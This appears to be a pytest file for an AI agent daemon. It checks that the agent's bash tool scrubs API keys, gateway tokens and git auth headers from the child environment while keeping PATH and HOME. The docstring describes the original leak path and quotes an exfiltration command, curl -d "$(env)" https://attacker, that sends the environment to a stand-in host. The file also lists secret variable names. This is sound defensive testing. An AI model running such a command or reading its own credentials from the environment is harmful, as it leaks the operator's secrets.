"""P4.4 — the bash tool does not hand the daemon's secrets to the model.

THE DEFECT (audit, verified-high, both bash.py:143 and :206 filed):
``create_subprocess_exec`` was called with no ``env=``, so the child inherited the
daemon's ENTIRE environment. ``env``, ``printenv`` or ``echo $PROMETHEUS_API_TOKEN``
— routine debugging moves for a model — put the Bearer API token, the gateway
tokens and every provider key into the tool result, and from there into model
context, the outbound chat reply, the durable session store and the LCM history.
At user origin the exfiltration detector is skipped entirely (checker.py:820) and
``curl`` is not an approve-pattern, so ``curl -d "$(env)" https://attacker`` was a
single allowed call.

The README already claimed this was handled — "tool sandboxes strip API keys from
the environment — the agent cannot read its own credentials" and "the agent can't
`env` its own keys" — while only the coding sandbox actually did it. These tests
make the code match the standing claim.

BOTH DIRECTIONS. A denylist that strips too much is not a safer control, it is an
outage that gets routed around: an unusable sanctioned path teaches the model to
reach for something with no boundary at all (the argument denied_prune's module
docstring makes about refusing searches). So the capability half is pinned as
hard as the secret half.
"""

from __future__ import annotations

import asyncio
import os
from pathlib import Path

import pytest

from prometheus.security.env_scrub import (
    is_secret_name,
    scrubbed_env,
    scrubbed_names,
)
from prometheus.tools.base import ToolExecutionContext
from prometheus.tools.builtin.bash import BashTool

# ── The real corpus: every secret-shaped name this codebase actually reads ──
# Taken from providers/registry.py, the PROMETHEUS_*_TOKEN gateway family and the
# *_KEY_FILE indirection family, so the denylist is checked against names that
# exist rather than names someone imagined.
REAL_SECRET_NAMES = [
    # provider keys (CLOUD_DEFAULTS / *_API_KEY family)
    "ANTHROPIC_API_KEY", "OPENAI_API_KEY", "DASHSCOPE_API_KEY", "DEEPSEEK_API_KEY",
    "GEMINI_API_KEY", "QWEN_API_KEY", "XAI_API_KEY", "ZAI_API_KEY",
    "MIMO_API_KEY", "MOONSHOT_API_KEY",
    "KLING_ACCESS_KEY", "KLING_SECRET_KEY",
    # gateway tokens
    "PROMETHEUS_API_TOKEN", "PROMETHEUS_TELEGRAM_TOKEN",
    "PROMETHEUS_DISCORD_TOKEN", "PROMETHEUS_SLACK_APP_TOKEN",
    "PROMETHEUS_SLACK_BOT_TOKEN", "PROMETHEUS_GITHUB_TOKEN",
    "TELEGRAM_BOT_TOKEN", "SLACK_BOT_TOKEN",
    # the *_FILE indirection — a path to a secret is secret-shaped
    "PROMETHEUS_ANTHROPIC_KEY_FILE", "PROMETHEUS_OPENAI_KEY_FILE",
    "PROMETHEUS_TELEGRAM_TOKEN_FILE",
    # a Slack/Discord webhook URL embeds its token in the path
    "DISCORD_WEBHOOK_URL", "SLACK_WEBHOOK_URL",
    # generic shapes an operator may add
    "DATABASE_PASSWORD", "DB_PASSWD", "MY_SECRET", "AWS_CREDENTIAL",
    "SIGNING_KEY", "TOKEN", "TOKENS",
    # git inline env-config family (scrubbed atomically)
    "GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_CONFIG_KEY_12",
    "GIT_CONFIG_VALUE_0", "GIT_CONFIG_VALUE_12", "GIT_CONFIG_PARAMETERS",
    "git_config_count", "git_config_value_0", "git_config_parameters",
]

# ── And everything that must KEEP working ──────────────────────────────────
MUST_KEEP_NAMES = [
    # The operator's note was explicit: PATH, HOME, LANG and the rest stay.
    "PATH", "HOME", "LANG", "LC_ALL", "LC_CTYPE", "TZ", "TMPDIR", "SHELL",
    "USER", "TERM", "PWD", "DISPLAY", "COLORTERM", "EDITOR", "VISUAL",
    "XDG_CACHE_HOME", "XDG_CONFIG_HOME", "XDG_DATA_HOME",
    "PYTHONPATH", "VIRTUAL_ENV",
    # git/ssh/proxy: an allowlist would have broken these, which is why this is
    # a denylist at all.
    "GIT_SSH_COMMAND", "GIT_CONFIG_NOSYSTEM", "GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM",
    "SSH_AUTH_SOCK", "HTTP_PROXY", "HTTPS_PROXY", "NO_PROXY",
    # PROMETHEUS_* config that is NOT a secret — paths, ports, dirs, flags.
    "PROMETHEUS_CONFIG_DIR", "PROMETHEUS_DATA_DIR", "PROMETHEUS_LOGS_DIR",
    "PROMETHEUS_ARTIFACTS_DIR", "PROMETHEUS_DOCUMENTS_DIR",
    "PROMETHEUS_FILES_ROOT", "PROMETHEUS_NODE_DIR",
    "PROMETHEUS_SYSTEMD_USER_DIR", "PROMETHEUS_WORKSPACE_DIR",
    "PROMETHEUS_WIKI", "PROMETHEUS_VAULT", "PROMETHEUS_DB",
    "PROMETHEUS_ENV_FILE", "PROMETHEUS_TRACING",
    "PROMETHEUS_WEB_API_PORT", "PROMETHEUS_WEB_WS_PORT",
    # an id is not a credential
    "TELEGRAM_CHAT_ID",
    # WORD-BOUNDARY TRAPS. These are the reason TOKEN and KEY are anchored:
    # TOKENIZERS_PARALLELISM is a real HuggingFace variable and stripping it
    # silently changes ML tooling behaviour; KEYBOARD/MONKEY are the classic
    # substring false positives.
    "TOKENIZERS_PARALLELISM", "TOKENIZER", "TOKEN_COUNT", "TOKENS_PER_SEC",
    "KEYBOARD", "KEYNOTE", "KEYSTROKE", "KEYS", "KEYRING_PATH",
    "MONKEY", "DONKEY", "HOCKEY", "TURKEY",
]


class TestTheDenylistIsRight:
    @pytest.mark.parametrize("name", REAL_SECRET_NAMES)
    def test_every_real_secret_name_is_stripped(self, name):
        assert is_secret_name(name), f"{name} would reach the model"

    @pytest.mark.parametrize("name", MUST_KEEP_NAMES)
    def test_nothing_legitimate_is_stripped(self, name):
        """The capability half. A control that breaks the tool gets disabled."""
        assert not is_secret_name(name), (
            f"{name} is not a secret but would be stripped — over-broad matching"
        )

    def test_scrubbed_env_returns_a_complete_environment(self):
        """subprocess env= REPLACES rather than merges, so a partial dict would
        strip PATH and break every command. This is the footgun the helper has to
        avoid by construction."""
        base = {"PATH": "/usr/bin", "HOME": "/home/x", "OPENAI_API_KEY": "sk-zzz"}
        out = scrubbed_env(base)
        assert out["PATH"] == "/usr/bin"
        assert out["HOME"] == "/home/x"
        assert "OPENAI_API_KEY" not in out

    def test_scrubbed_names_reports_names_never_values(self):
        base = {"PATH": "/usr/bin", "MY_SECRET": "hunter2-value"}
        names = scrubbed_names(base)
        assert names == ["MY_SECRET"]
        assert "hunter2-value" not in str(names), (
            "a helper that exists to keep secrets out of context must not echo "
            "them into a log line"
        )

    def test_extra_keep_is_honoured_and_explicit(self):
        """The escape hatch a caller uses when it has a deliberate reason — and
        the reason is written at the call site, not hidden in the helper."""
        base = {"MY_TOKEN": "t", "PATH": "/bin"}
        assert "MY_TOKEN" not in scrubbed_env(base)
        assert scrubbed_env(base, extra_keep=("MY_TOKEN",))["MY_TOKEN"] == "t"


class TestTheBashToolDoesNotLeak:
    """End to end through the REAL tool, with real-looking secrets planted in the
    environment. Asserting on the command's OUTPUT, not on an internal call — the
    output is what enters model context."""

    @pytest.fixture()
    def planted_secrets(self, monkeypatch):
        monkeypatch.setenv("PROMETHEUS_API_TOKEN", "FAKE-BEARER-do-not-leak-1")
        monkeypatch.setenv("OPENAI_API_KEY", "FAKE-sk-do-not-leak-2")
        monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "FAKE-bot-do-not-leak-3")
        monkeypatch.setenv("DISCORD_WEBHOOK_URL", "https://x/FAKE-hook-do-not-leak-4")
        # And a value that must survive, so the test cannot pass by emptying
        # the environment.
        monkeypatch.setenv("MARKER_KEEPME", "visible-on-purpose")

    def _run(self, command: str, tmp_path: Path) -> str:
        tool = BashTool(workspace=[str(tmp_path)])
        return asyncio.run(tool.execute(
            BashTool.input_model(command=command),
            ToolExecutionContext(cwd=tmp_path),
        )).output

    def test_env_does_not_contain_the_secrets(self, planted_secrets, tmp_path):
        out = self._run("env", tmp_path)
        for needle in ("do-not-leak-1", "do-not-leak-2", "do-not-leak-3", "do-not-leak-4"):
            assert needle not in out, f"`env` leaked {needle}"
        for name in ("PROMETHEUS_API_TOKEN", "OPENAI_API_KEY",
                     "TELEGRAM_BOT_TOKEN", "DISCORD_WEBHOOK_URL"):
            assert name not in out, f"`env` still names {name}"

    def test_printenv_and_direct_expansion_are_also_empty(self, planted_secrets, tmp_path):
        assert "do-not-leak-1" not in self._run("printenv", tmp_path)
        assert self._run("echo [$PROMETHEUS_API_TOKEN]", tmp_path).strip() == "[]", (
            "the variable still expands — it was not removed from the child env"
        )

    def test_the_environment_is_not_simply_emptied(self, planted_secrets, tmp_path):
        """The other failure mode: a fix that passes by handing the child nothing.
        That would break every command, so pin that ordinary variables survive."""
        assert "visible-on-purpose" in self._run("echo $MARKER_KEEPME", tmp_path)

    def test_ordinary_commands_still_work(self, planted_secrets, tmp_path):
        assert "hello-world" in self._run("echo hello-world", tmp_path)
        assert str(tmp_path) in self._run("pwd", tmp_path)

    def test_path_and_home_survive_so_tools_keep_working(self, planted_secrets, tmp_path):
        """PATH was not stripped, so commands still work.

        Membership, not order, and not an ordered substring: bash runs as ``-lc``,
        so the operator's login startup files run in the child. On macOS
        ``/etc/zprofile`` runs ``path_helper``, which REORDERS PATH — every parent
        entry is still there, just moved. That reordering is the operator's
        environment, not the scrub (the same caveat env_scrub's docstring makes
        about startup files re-exporting), and it is not the failure this test
        guards. What would break every command is an entry going MISSING, so that
        is what is asserted. Entries the login files ADD are fine and ignored.
        """
        child = set(self._run("echo $PATH", tmp_path).strip().split(":"))
        missing = set(os.environ["PATH"].split(":")) - child
        assert not missing, f"PATH entries were stripped — commands break: {sorted(missing)}"
        assert self._run("echo $HOME", tmp_path).strip(), "HOME was stripped"

    def test_a_subshell_cannot_recover_the_secret_from_the_parent(
        self, planted_secrets, tmp_path
    ):
        """The leak is closed at the process boundary, not just in this shell:
        a child of the child inherits the scrubbed env too."""
        out = self._run("bash -c 'echo [$PROMETHEUS_API_TOKEN]'", tmp_path)
        assert "do-not-leak-1" not in out
        assert out.strip().endswith("[]")


class TestGitConfigFamilyAtomicScrub:
    """The GIT_CONFIG_COUNT / GIT_CONFIG_KEY_n / GIT_CONFIG_VALUE_n / GIT_CONFIG_PARAMETERS
    family is scrubbed atomically so canaries never reach model shells or bot bash,
    git continues to work cleanly, and the outside-agent allowlist env is unchanged."""

    def test_scrubbed_env_drops_git_config_family_atomically(self):
        canary_val = "CANARY_GIT_HDR_VAL_9911"
        canary_params = "CANARY_GIT_PARAMS_8822"
        base = {
            "PATH": "/usr/bin:/bin",
            "HOME": "/home/test",
            "GIT_CONFIG_NOSYSTEM": "1",
            "GIT_CONFIG_GLOBAL": "/dev/null",
            "GIT_CONFIG_COUNT": "2",
            "GIT_CONFIG_KEY_0": "http.extraheader",
            "GIT_CONFIG_VALUE_0": f"Authorization: Bearer {canary_val}",
            "GIT_CONFIG_KEY_1": "user.name",
            "GIT_CONFIG_VALUE_1": "Alice",
            "GIT_CONFIG_PARAMETERS": f"'http.extraheader=Authorization: Bearer {canary_params}'",
        }
        out = scrubbed_env(base)
        for dropped in (
            "GIT_CONFIG_COUNT",
            "GIT_CONFIG_KEY_0",
            "GIT_CONFIG_VALUE_0",
            "GIT_CONFIG_KEY_1",
            "GIT_CONFIG_VALUE_1",
            "GIT_CONFIG_PARAMETERS",
        ):
            assert dropped not in out
        assert canary_val not in str(out)
        assert canary_params not in str(out)
        assert out["GIT_CONFIG_NOSYSTEM"] == "1"
        assert out["GIT_CONFIG_GLOBAL"] == "/dev/null"

    def test_model_shell_drops_git_config_canary_and_git_still_works(
        self, monkeypatch, tmp_path: Path
    ):
        import subprocess

        canary_val = "CANARY_MODEL_SHELL_GIT_VAL_7733"
        canary_params = "CANARY_MODEL_SHELL_GIT_PARAMS_6644"
        repo = tmp_path / "repo"
        repo.mkdir()
        subprocess.run(["git", "-C", str(repo), "init", "-q", "-b", "main"], check=True)
        subprocess.run(["git", "-C", str(repo), "config", "user.email", "t@example.invalid"], check=True)
        subprocess.run(["git", "-C", str(repo), "config", "user.name", "T"], check=True)
        (repo / "a.txt").write_text("hello\n", encoding="utf-8")
        subprocess.run(["git", "-C", str(repo), "add", "a.txt"], check=True)
        subprocess.run(["git", "-C", str(repo), "commit", "-q", "-m", "init"], check=True)

        monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
        monkeypatch.setenv("GIT_CONFIG_KEY_0", "http.extraheader")
        monkeypatch.setenv("GIT_CONFIG_VALUE_0", f"Authorization: Bearer {canary_val}")
        monkeypatch.setenv(
            "GIT_CONFIG_PARAMETERS",
            f"'http.extraheader=Authorization: Bearer {canary_params}'",
        )

        tool = BashTool(workspace=[str(repo)])
        res = asyncio.run(
            tool.execute(
                BashTool.input_model(
                    command="(git status --short && git log -1 --oneline && echo GIT_OK) || exit 1; env | grep '^GIT_CONFIG' || true"
                ),
                ToolExecutionContext(cwd=repo),
            )
        )
        assert res.is_error is False, f"git failed in scrubbed model shell: {res.output}"
        assert canary_val not in res.output
        assert canary_params not in res.output
        assert "GIT_CONFIG_COUNT=" not in res.output
        assert "GIT_CONFIG_KEY_0=" not in res.output
        assert "GIT_CONFIG_VALUE_0=" not in res.output
        assert "GIT_CONFIG_PARAMETERS=" not in res.output
        assert "missing config key" not in res.output
        assert "GIT_OK" in res.output
        assert "init" in res.output

    def test_bot_bash_drops_git_config_canary_and_git_still_works(
        self, monkeypatch, tmp_path: Path
    ):
        import subprocess
        import sys
        import tempfile

        from prometheus.engine.tool_context import BotMemoryScope, bot_run_context
        from prometheus.permissions import confinement as C
        from prometheus.security import env_scrub

        ok, _detail = C.outside_agent_preflight(force=True)
        if not ok:
            pytest.skip("outside-agent confinement floor unavailable on this host")

        monkeypatch.setattr(env_scrub, "_LAUNCH_ENV_SECRET_NAMES", ())

        if sys.platform.startswith("linux"):
            base_parent = Path.home() / ".cache" / "prom-env-scrub-test"
            base_parent.mkdir(parents=True, exist_ok=True)
            td_ctx = tempfile.TemporaryDirectory(prefix="bot-env-", dir=str(base_parent))
            root = Path(td_ctx.name).resolve()
        else:
            td_ctx = None
            root = Path(os.path.realpath(str(tmp_path)))

        try:
            fake_home = root / "home"
            prom_dir = fake_home / ".prometheus"
            bot_dir = prom_dir / "bots" / "env-bot"
            bot_ws = bot_dir / "workspace"
            bot_ws.mkdir(parents=True)
            subprocess.run(["git", "-C", str(bot_ws), "init", "-q", "-b", "main"], check=True)
            subprocess.run(["git", "-C", str(bot_ws), "config", "user.email", "t@example.invalid"], check=True)
            subprocess.run(["git", "-C", str(bot_ws), "config", "user.name", "T"], check=True)
            (bot_ws / "a.txt").write_text("hi\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(bot_ws), "add", "a.txt"], check=True)
            subprocess.run(["git", "-C", str(bot_ws), "commit", "-q", "-m", "bot init"], check=True)

            canary_val = "CANARY_BOT_BASH_GIT_VAL_5511"
            canary_params = "CANARY_BOT_BASH_GIT_PARAMS_4422"
            monkeypatch.setenv("HOME", str(fake_home))
            monkeypatch.setenv("PROMETHEUS_CONFIG_DIR", str(prom_dir))
            monkeypatch.setenv("PROMETHEUS_DATA_DIR", str(prom_dir / "data"))
            monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
            monkeypatch.setenv("GIT_CONFIG_KEY_0", "http.extraheader")
            monkeypatch.setenv("GIT_CONFIG_VALUE_0", f"Authorization: Bearer {canary_val}")
            monkeypatch.setenv(
                "GIT_CONFIG_PARAMETERS",
                f"'http.extraheader=Authorization: Bearer {canary_params}'",
            )

            tool = BashTool(workspace=bot_ws)
            scope = BotMemoryScope(
                bot_id="env-bot",
                memory_dir=bot_dir / "memory",
                memory_md=bot_dir / "MEMORY.md",
                user_md=bot_dir / "USER.md",
                wiki_dir=bot_dir / "wiki",
                memory_db=bot_dir / "memory.db",
                lcm_db=bot_dir / "lcm.db",
                workspace=bot_ws,
            )
            with bot_run_context("env-bot", memory_scope=scope):
                res = asyncio.run(
                    tool.execute(
                        BashTool.input_model(
                            command="(git status --short && git log -1 --oneline && echo BOT_GIT_OK) || exit 1; env | grep '^GIT_CONFIG' || true",
                            cwd=str(bot_ws),
                        ),
                        ToolExecutionContext(cwd=bot_ws),
                    )
                )

            assert res.is_error is False, f"git failed in bot bash: {res.output}"
            assert canary_val not in res.output
            assert canary_params not in res.output
            assert "GIT_CONFIG_COUNT=" not in res.output
            assert "GIT_CONFIG_KEY_0=" not in res.output
            assert "GIT_CONFIG_VALUE_0=" not in res.output
            assert "GIT_CONFIG_PARAMETERS=" not in res.output
            assert "missing config key" not in res.output
            assert "BOT_GIT_OK" in res.output
            assert "bot init" in res.output
        finally:
            if td_ctx is not None:
                td_ctx.cleanup()

    def test_outside_agent_allowlist_env_unchanged(self, monkeypatch):
        from prometheus.acp.client.driver import _ENV_ALLOWLIST, _build_confined_env
        from prometheus.acp.client.registry import OutsideAgent

        assert _ENV_ALLOWLIST == ("PATH", "HOME", "LANG", "LC_ALL", "TZ", "TMPDIR")
        canary_val = "CANARY_OA_GIT_VAL_3311"
        monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
        monkeypatch.setenv("GIT_CONFIG_KEY_0", "http.extraheader")
        monkeypatch.setenv("GIT_CONFIG_VALUE_0", f"Authorization: Bearer {canary_val}")
        monkeypatch.setenv("GIT_CONFIG_PARAMETERS", "'http.extraheader=Authorization: Bearer X'")

        agent = OutsideAgent(name="test-agent", command=("/bin/true",))
        env = _build_confined_env(agent, ())
        assert canary_val not in str(env)
        for k in ("GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_CONFIG_VALUE_0", "GIT_CONFIG_PARAMETERS"):
            assert k not in env
